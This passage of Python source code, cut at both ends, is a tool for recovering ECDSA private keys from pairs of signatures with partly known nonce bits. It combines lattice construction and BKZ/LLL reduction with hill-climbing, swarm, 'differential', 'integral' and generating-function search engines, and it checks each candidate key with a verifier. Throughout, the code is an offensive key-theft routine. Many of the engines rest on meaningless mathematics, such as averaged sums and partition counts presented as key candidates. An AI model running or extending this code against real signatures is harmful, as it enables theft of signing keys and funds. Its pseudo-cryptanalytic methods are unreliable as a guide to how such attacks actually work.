                if i != j and random.random() < p_edge:
                    M[i, j] = int(delta_z * scale * random.randint(1, 5))
        return M

    @staticmethod
    def build_scale_free_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, m0=3):
        import random
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        degrees = [0] * dim
        edges = []
        for i in range(1, min(m0 + 1, dim)):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i > 1:
                M[i, 1] = int(delta_z * scale)
                edges.append((i, 1))
                degrees[i] += 1
                degrees[1] += 1
        for i in range(m0 + 1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            total_degree = sum(degrees[:i]) + 1
            for _ in range(m0):
                if total_degree == 0:
                    break
                r = random.randint(0, total_degree - 1)
                cumsum = 0
                for j in range(1, i):
                    cumsum += degrees[j] + 1
                    if cumsum >= r:
                        M[i, j] = int(delta_z * scale)
                        degrees[i] += 1
                        degrees[j] += 1
                        break
        return M

    @staticmethod
    def build_small_world_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, k=4, p_rewire=0.3):
        import random
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        random.seed(42)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, k // 2 + 1):
                left = (i - j) % dim
                right = (i + j) % dim
                if left > 0 and random.random() > p_rewire:
                    M[i, left] = int(delta_z * scale)
                elif left > 0 and random.random() < p_rewire:
                    rewire = random.randint(1, dim - 1)
                    if rewire != i:
                        M[i, rewire] = int(delta_z * scale)
                if right > 0 and right != i and random.random() > p_rewire:
                    M[i, right] = int(delta_z * scale)
                elif right > 0 and right != i and random.random() < p_rewire:
                    rewire = random.randint(1, dim - 1)
                    if rewire != i:
                        M[i, rewire] = int(delta_z * scale)
        return M

    @staticmethod
    def build_complete_bipartite_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        n1 = dim // 2
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i <= n1:
                for j in range(n1 + 1, dim):
                    M[i, j] = int(delta_z * scale)
            else:
                for j in range(1, n1 + 1):
                    M[i, j] = int(delta_z * scale)
        return M

    @staticmethod
    def build_tree_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, branch_factor=2):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            parent = (i - 1) // branch_factor + 1
            if parent > 0 and parent < dim and parent != i:
                M[i, parent] = int(delta_z * scale)
        return M

class AdvancedHillClimbingEngine:
    @staticmethod
    def stochastic_hill_climbing(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_steps=50000, noise_factor=0.1):
        import random, math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        current = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        best = current
        best_score = objective(best)
        for _ in range(max_steps):
            step = int(random.gauss(0, max(1, N_val // 1000000 * noise_factor)))
            neighbor = (current + step) % N_val
            score = objective(neighbor)
            if score <= best_score or random.random() < math.exp(-(score - best_score) / max(best_score * noise_factor, 1)):
                current = neighbor
                if score < best_score:
                    best_score = score
                    best = current
                    if best_score == 0:
                        if verifier.check_key(best, sig=cluster[0], full_k=None):
                            return best
        if best_score < 10:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

    @staticmethod
    def random_restart_hill_climbing(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, num_restarts=20, steps_per_restart=5000):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        global_best = base
        global_best_score = objective(base)
        for restart in range(num_restarts):
            radius = N_val // max(100, 10000 // (restart + 1))
            current = (base + random.randint(-radius, radius)) % N_val
            current_score = objective(current)
            for _ in range(steps_per_restart):
                for step in [1, 10, 100, 1000, 10000]:
                    for direction in [-1, 1]:
                        neighbor = (current + direction * step) % N_val
                        score = objective(neighbor)
                        if score < current_score:
                            current = neighbor
                            current_score = score
                            break
                    else:
                        continue
                    break
                else:
                    break
            if current_score < global_best_score:
                global_best_score = current_score
                global_best = current
            if global_best_score == 0:
                if verifier.check_key(global_best, sig=cluster[0], full_k=None):
                    return global_best
        if global_best_score < 10:
            if verifier.check_key(global_best, sig=cluster[0], full_k=None):
                return global_best
        return None

    @staticmethod
    def iterative_deepening_hill_climbing(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_depth=6):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        def depth_limited_search(node, depth, visited):
            if depth == 0:
                return node
            best = node
            best_score = objective(best)
            for step in [1, 10, 100, 1000, 10000, 100000]:
                for direction in [-1, 1]:
                    child = (node + direction * step) % N_val
                    if child not in visited:
                        visited.add(child)
                        score = objective(child)
                        if score < best_score:
                            result = depth_limited_search(child, depth - 1, visited)
                            result_score = objective(result)
                            if result_score < best_score:
                                best = result
                                best_score = result_score
            return best
        global_best = base
        global_best_score = objective(base)
        for depth in range(1, max_depth + 1):
            visited = set([global_best])
            result = depth_limited_search(global_best, depth, visited)
            result_score = objective(result)
            if result_score < global_best_score:
                global_best = result
                global_best_score = result_score
            if global_best_score == 0:
                if verifier.check_key(global_best, sig=cluster[0], full_k=None):
                    return global_best
        if global_best_score < 10:
            if verifier.check_key(global_best, sig=cluster[0], full_k=None):
                return global_best
        return None

class SwarmIntelligenceEngine:
    @staticmethod
    def ant_colony_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, num_ants=50, iterations=200):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        pheromone = {}
        best_solution = base
        best_score = objective(base)
        evaporation = 0.5
        for _ in range(iterations):
            for ant in range(num_ants):
                radius = N_val // max(100, iterations - _ + 1)
                start = (base + random.randint(-radius, radius)) % N_val
                current = start
                current_score = objective(current)
                for step in [1000000, 100000, 10000, 1000, 100, 10, 1]:
                    for direction in [-1, 1]:
                        neighbor = (current + direction * step) % N_val
                        pheromone_val = pheromone.get(neighbor, 1.0)
                        neighbor_score = objective(neighbor)
                        if neighbor_score < current_score or random.random() < pheromone_val / (pheromone_val + 1):
                            current = neighbor
                            current_score = neighbor_score
                            pheromone[neighbor] = pheromone.get(neighbor, 1.0) + 1.0 / (1 + neighbor_score)
                if current_score < best_score:
                    best_score = current_score
                    best_solution = current
                if best_score == 0:
                    if verifier.check_key(best_solution, sig=cluster[0], full_k=None):
                        return best_solution
            for key in list(pheromone.keys()):
                pheromone[key] *= evaporation
        if best_score < 10:
            if verifier.check_key(best_solution, sig=cluster[0], full_k=None):
                return best_solution
        return None

    @staticmethod
    def artificial_bee_colony(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, num_bees=30, iterations=100):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        foodsources = [(base + random.randint(-N_val // 100, N_val // 100)) % N_val for _ in range(num_bees)]
        fitness = [1.0 / (1 + objective(f)) for f in foodsources]
        best = foodsources[fitness.index(max(fitness))]
        best_score = objective(best)
        limit = 20
        trial = [0] * num_bees
        for _ in range(iterations):
            total_fitness = sum(fitness)
            probabilities = [f / total_fitness for f in fitness]
            for i in range(num_bees):
                if random.random() < probabilities[i]:
                    partner = random.randint(0, num_bees - 1)
                    if partner != i:
                        new_source = (foodsources[i] + random.randint(-1000, 1000)) % N_val
                        new_fit = 1.0 / (1 + objective(new_source))
                        if new_fit > fitness[i]:
                            foodsources[i] = new_source
                            fitness[i] = new_fit
                            trial[i] = 0
                        else:
                            trial[i] += 1
            for i in range(num_bees):
                if trial[i] > limit:
                    foodsources[i] = (base + random.randint(-N_val // 50, N_val // 50)) % N_val
                    fitness[i] = 1.0 / (1 + objective(foodsources[i]))
                    trial[i] = 0
            current_best_idx = fitness.index(max(fitness))
            if objective(foodsources[current_best_idx]) < best_score:
                best = foodsources[current_best_idx]
                best_score = objective(best)
            if best_score == 0:
                if verifier.check_key(best, sig=cluster[0], full_k=None):
                    return best
        if best_score < 10:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

    @staticmethod
    def firefly_algorithm(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, num_fireflies=40, iterations=100):
        import random, math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        fireflies = [(base + random.randint(-N_val // 100, N_val // 100)) % N_val for _ in range(num_fireflies)]
        intensity = [1.0 / (1 + objective(f)) for f in fireflies]
        alpha = 0.2
        beta0 = 1.0
        gamma = 0.01
        best = fireflies[intensity.index(max(intensity))]
        best_score = objective(best)
        for _ in range(iterations):
            for i in range(num_fireflies):
                for j in range(num_fireflies):
                    if intensity[j] > intensity[i]:
                        dist = abs(fireflies[i] - fireflies[j])
                        beta = beta0 * math.exp(-gamma * (dist ** 2) / (N_val ** 2))
                        step = int(beta * (fireflies[j] - fireflies[i]) + alpha * random.gauss(0, N_val // 10000))
                        fireflies[i] = (fireflies[i] + step) % N_val
                        intensity[i] = 1.0 / (1 + objective(fireflies[i]))
                        if objective(fireflies[i]) < best_score:
                            best = fireflies[i]
                            best_score = objective(best)
            alpha *= 0.98
            if best_score == 0:
                if verifier.check_key(best, sig=cluster[0], full_k=None):
                    return best
        if best_score < 10:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

class DifferentialAnalysisEngine:
    @staticmethod
    def differential_cryptanalysis_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        for delta in [1, 2, 4, 8, 16, 32, 64, 128, 256, 512, 1024, 2048, 4096, 8192, 16384]:
            for sign in [1, -1]:
                test = (d_approx + sign * delta * delta_r) % N_val
                if test > 0 and test < N_val:
                    candidates.append(test)
                test = (d_approx + sign * delta * delta_z) % N_val
                if test > 0 and test < N_val:
                    candidates.append(test)
        for i in range(1, 20):
            for j in range(1, 20):
                test = (d_approx + i * delta_r + j * delta_z) % N_val
                if test > 0 and test < N_val:
                    candidates.append(test)
                test = (d_approx + i * delta_r - j * delta_z) % N_val
                if test > 0 and test < N_val:
                    candidates.append(test)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def integral_cryptanalysis_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        integral = 0
        for i in range(1, 100):
            term = (delta_r * i + delta_z * (i * i)) % N_val
            integral = (integral + term) % N_val
        candidates = [(d_approx + integral) % N_val, (d_approx - integral) % N_val, (d_approx * integral) % N_val]
        for c in [integral // 2, integral // 3, integral * 2, integral * 3]:
            if c > 0 and c < N_val:
                candidates.append((d_approx + c) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def higher_order_differential(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, order=3):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        result = d_approx
        for _ in range(order):
            result = (result * delta_r + delta_z) % N_val
        candidates = [result]
        for i in range(1, 100):
            candidates.append((result + i * delta_r) % N_val)
            candidates.append((result + i * delta_z) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

class IntegralApproachEngine:
    @staticmethod
    def riemann_sum_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, num_points=1000):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        step = N_val // num_points
        integral_sum = 0
        for i in range(num_points):
            x = i * step
            val = (delta_r * x + delta_z) % N_val
            integral_sum = (integral_sum + val) % N_val
        avg = integral_sum // num_points
        candidates = [(d_approx + avg) % N_val, (d_approx - avg) % N_val, avg]
        for offset in [1, 2, 3, 4, 5, 10, 20, 50, 100]:
            candidates.append((avg + offset * delta_r) % N_val)
            candidates.append((avg + offset * delta_z) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def monte_carlo_integral(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, num_samples=10000):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        samples = []
        for _ in range(num_samples):
            x = random.randint(0, N_val - 1)
            val = (delta_r * x + delta_z) % N_val
            samples.append(val)
        mean = sum(samples) // len(samples)
        candidates = [(d_approx + mean) % N_val, mean]
        for i in range(1, 100):
            candidates.append((mean + i * delta_r) % N_val)
            candidates.append((mean + i * delta_z) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def trapezoidal_rule_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, num_points=500):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        step = N_val // num_points
        total = 0
        for i in range(num_points + 1):
            x = i * step
            coeff = 1 if i in [0, num_points] else 2
            val = (delta_r * x + delta_z) % N_val
            total += coeff * val
        integral_approx = (total * step) // (2 * N_val)
        candidates = [(d_approx + integral_approx) % N_val, integral_approx]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def simpson_rule_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, num_points=200):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        if num_points % 2 != 0:
            num_points += 1
        step = N_val // num_points
        total = 0
        for i in range(num_points + 1):
            x = i * step
            if i == 0 or i == num_points:
                coeff = 1
            elif i % 2 == 0:
                coeff = 2
            else:
                coeff = 4
            val = (delta_r * x + delta_z) % N_val
            total += coeff * val
        integral_approx = (total * step) // (3 * N_val)
        candidates = [(d_approx + integral_approx) % N_val, integral_approx]
        return list(set(c for c in candidates if 0 < c < N_val))

class GeneratingFunctionEngine:
    @staticmethod
    def generating_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, max_degree=20):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        coeff_sum = 0
        for n in range(max_degree):
            coeff = (pow(delta_r, n, N_val) * pow(delta_z, max_degree - n, N_val)) % N_val
            coeff_sum = (coeff_sum + coeff) % N_val
        candidates = [(d_approx + coeff_sum) % N_val, coeff_sum]
        for i in range(1, 50):
            candidates.append((coeff_sum + i * delta_r) % N_val)
            candidates.append((coeff_sum + i * delta_z) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def exponential_generating_function(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, terms=20):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        total = 0
        for n in range(terms):
            factorial_n = math.factorial(n) if n < 20 else math.factorial(20) * (20 ** (n - 20))
            term = (pow(delta_r, n, N_val) // max(factorial_n, 1)) % N_val
            total = (total + term) % N_val
        candidates = [(d_approx + total) % N_val, total]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def partition_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, max_n=50):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        partitions = [1] + [0] * max_n
        for i in range(1, max_n + 1):
            for j in range(i, max_n + 1):
                partitions[j] = (partitions[j] + partitions[j - i]) % N_val
        p_sum = sum(partitions) % N_val
        candidates = [(d_approx + p_sum) % N_val, p_sum]
        return list(set(c for c in candidates if 0 < c < N_val))

class AdvancedLatticeBasisTransformations:
    @staticmethod
    def seysen_reduction(M, dim):
        import math
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        for _ in range(10):
            for i in range(min(dim, M_work.nrows)):
                for j in range(i+1, min(dim, M_work.nrows)):
                    vi = [int(M_work[i, k]) for k in range(M_work.ncols)]
                    vj = [int(M_work[j, k]) for k in range(M_work.ncols)]
                    dot = sum(a*b for a, b in zip(vi, vj))
                    ni = sum(a*a for a in vi)
                    nj = sum(a*a for a in vj)
                    if ni > 0 and nj > 0:
                        q = round(dot / ni)
                        if abs(q) > 0:
                            for k in range(M_work.ncols):
                                M_work[j, k] = int(M_work[j, k]) - q * int(M_work[i, k])
                        q2 = round(dot / nj)
                        if abs(q2) > 0:
                            for k in range(M_work.ncols):
                                M_work[i, k] = int(M_work[i, k]) - q2 * int(M_work[j, k])
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

    @staticmethod
    def korkine_zolotareff_reduction(M, dim):
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        try:
            LLL.reduction(M_work)
        except Exception:
            pass
        for i in range(min(dim - 1, M_work.nrows - 1)):
            vi = [int(M_work[i, k]) for k in range(M_work.ncols)]
            vj = [int(M_work[i+1, k]) for k in range(M_work.ncols)]
            dot = sum(a*b for a, b in zip(vi, vj))
            ni = sum(a*a for a in vi)
            if ni > 0:
                q = round(dot / ni)
                if abs(q) > 0:
                    for k in range(M_work.ncols):
                        M_work[i+1, k] = int(M_work[i+1, k]) - q * int(M_work[i, k])
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

    @staticmethod
    def minkowski_reduction(M, dim):
        import math
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        for _ in range(20):
            changed = False
            for i in range(min(dim, M_work.nrows)):
                for j in range(min(dim, M_work.nrows)):
                    if i == j:
                        continue
                    vi = [int(M_work[i, k]) for k in range(M_work.ncols)]
                    vj = [int(M_work[j, k]) for k in range(M_work.ncols)]
                    dot = sum(a*b for a, b in zip(vi, vj))
                    ni = sum(a*a for a in vi)
                    if ni > 0:
                        q = round(dot / ni)
                        if abs(q) > 0:
                            for k in range(M_work.ncols):
                                M_work[j, k] = int(M_work[j, k]) - q * int(M_work[i, k])
                            changed = True
            if not changed:
                break
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

    @staticmethod
    def gauss_reduction_2d(M, dim):
        if dim < 2:
            return M
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        for base in range(0, min(dim - 1, M_work.nrows - 1), 2):
            for _ in range(100):
                v1 = [int(M_work[base, k]) for k in range(M_work.ncols)]
                v2 = [int(M_work[base+1, k]) for k in range(M_work.ncols)]
                n1 = sum(a*a for a in v1)
                n2 = sum(a*a for a in v2)
                if n1 > n2:
                    for k in range(M_work.ncols):
                        M_work[base, k], M_work[base+1, k] = int(M_work[base+1, k]), int(M_work[base, k])
                    v1, v2 = v2, v1
                    n1, n2 = n2, n1
                if n1 == 0:
                    break
                dot = sum(a*b for a, b in zip(v1, v2))
                q = round(dot / n1)
                if abs(q) <= 0:
                    break
                for k in range(M_work.ncols):
                    M_work[base+1, k] = int(M_work[base+1, k]) - q * int(M_work[base, k])
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

    @staticmethod
    def dual_lattice_basis(M, dim):
        import math
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        try:
            G = GSO.Mat(M_work)
            G.update_gso()
            dual = IntegerMatrix(M.ncols, M.nrows)
            for i in range(min(dim, M.ncols)):
                for j in range(min(dim, M.nrows)):
                    r_jj = G.get_r(j, j)
                    if r_jj > 0:
                        dual[i, j] = int(M_work[j, i] * 1000000 // int(r_jj))
            for i in range(M.nrows):
                for j in range(M.ncols):
                    if j < dual.ncols and i < dual.nrows:
                        M[i, j] = int(dual[j, i])
        except Exception:
            pass
        return M

    @staticmethod
    def dual_reduce(M, dim):
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        try:
            LLL.reduction(M_work)
            AdvancedLatticeBasisTransformations.dual_lattice_basis(M_work, dim)
            LLL.reduction(M_work)
            AdvancedLatticeBasisTransformations.dual_lattice_basis(M_work, dim)
        except Exception:
            pass
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

    @staticmethod
    def sdbkz_reduction(M, dim):
        import math
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        try:
            LLL.reduction(M_work)
        except Exception:
            pass
        block_size = min(40, dim // 2)
        for _ in range(5):
            for i in range(0, min(dim - block_size, M_work.nrows - block_size)):
                sub_M = IntegerMatrix(block_size, M_work.ncols)
                for r in range(block_size):
                    for c in range(M_work.ncols):
                        sub_M[r, c] = int(M_work[i + r, c])
                try:
                    BKZ.reduction(sub_M, BKZ.Param(block_size=min(block_size, 40), max_loops=5, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                    for r in range(block_size):
                        for c in range(M_work.ncols):
                            M_work[i + r, c] = int(sub_M[r, c])
                except Exception:
                    continue
            try:
                LLL.reduction(M_work)
            except Exception:
                pass
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

class BlockReductionVariants:
    @staticmethod
    def recursive_bkz(M, dim, block_size=None):
        if block_size is None:
            block_size = min(20, dim)
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        try:
            if block_size <= 2:
                AdvancedLatticeBasisTransformations.gauss_reduction_2d(M_work, dim)
            else:
                BKZ.reduction(M_work, BKZ.Param(block_size=min(block_size, dim), max_loops=8, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
        except Exception:
            pass
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

    @staticmethod
    def local_block_reduction(M, dim, block_size=20):
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        for start in range(0, min(dim, M_work.nrows) - block_size + 1, block_size // 2):
            sub_M = IntegerMatrix(block_size, M_work.ncols)
            for r in range(block_size):
                for c in range(M_work.ncols):
                    sub_M[r, c] = int(M_work[start + r, c])
            try:
                BKZ.reduction(sub_M, BKZ.Param(block_size=min(block_size, 40), max_loops=6, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                for r in range(block_size):
                    for c in range(M_work.ncols):
                        M_work[start + r, c] = int(sub_M[r, c])
            except Exception:
                continue
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

    @staticmethod
    def extreme_pruning_reduction(M, dim, block_size=30):
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        for radius in [1.0, 1.2, 1.5, 2.0]:
            sub_M = IntegerMatrix(min(block_size, dim), M_work.ncols)
            for r in range(min(block_size, dim)):
                for c in range(M_work.ncols):
                    sub_M[r, c] = int(M_work[r, c])
            try:
                BKZ.reduction(sub_M, BKZ.Param(block_size=min(block_size, 40), max_loops=10, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT | BKZ.GH_BND))
                for r in range(min(block_size, dim)):
                    for c in range(M_work.ncols):
                        M_work[r, c] = int(sub_M[r, c])
            except Exception:
                continue
        try:
            LLL.reduction(M_work)
        except Exception:
            pass
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

    @staticmethod
    def progressive_deepening(M, dim, max_block=60):
        M_work = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_work[i, j] = int(M[i, j])
        block = min(10, dim)
        while block <= min(max_block, dim):
            try:
                BKZ.reduction(M_work, BKZ.Param(block_size=block, max_loops=8, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                quality = LatticeQualityMetrics.reduction_quality_score(M_work, dim)
                if quality > 0.8:
                    break
            except Exception:
                try:
                    LLL.reduction(M_work)
                except Exception:
                    pass
            block += 10
        for i in range(M.nrows):
            for j in range(M.ncols):
                M[i, j] = int(M_work[i, j])
        return M

class ExtendedLatticePreconditioner:
    @staticmethod
    def weighted_orthogonalization(M, dim, weights=None):
        if weights is None:
            weights = [1.0] * dim
        G = GSO.Mat(M); G.update_gso()
        for i in range(min(dim, M.nrows)):
            for j in range(i):
                mu = G.get_mu(i, j)
                if abs(mu) > 0.5 * weights[j]:
                    q = round(mu / weights[j])
                    if abs(q) > 0:
                        for c in range(M.ncols):
                            M[i, c] = int(M[i, c]) - q * int(M[j, c])
                        G = GSO.Mat(M); G.update_gso()
        return M

    @staticmethod
    def randomized_size_reduction(M, dim, passes=5):
        import random
        for _ in range(passes):
            for i in range(min(dim, M.nrows)):
                for j in range(i):
                    mu_val = sum(int(M[i, c]) * int(M[j, c]) for c in range(M.ncols))
                    norm_j = sum(int(M[j, c])**2 for c in range(M.ncols))
                    if norm_j > 0:
                        q = round(mu_val / norm_j)
                        if abs(q) > 0 and random.random() < 0.7:
                            for c in range(M.ncols):
                                M[i, c] = int(M[i, c]) - q * int(M[j, c])
        return M

    @staticmethod
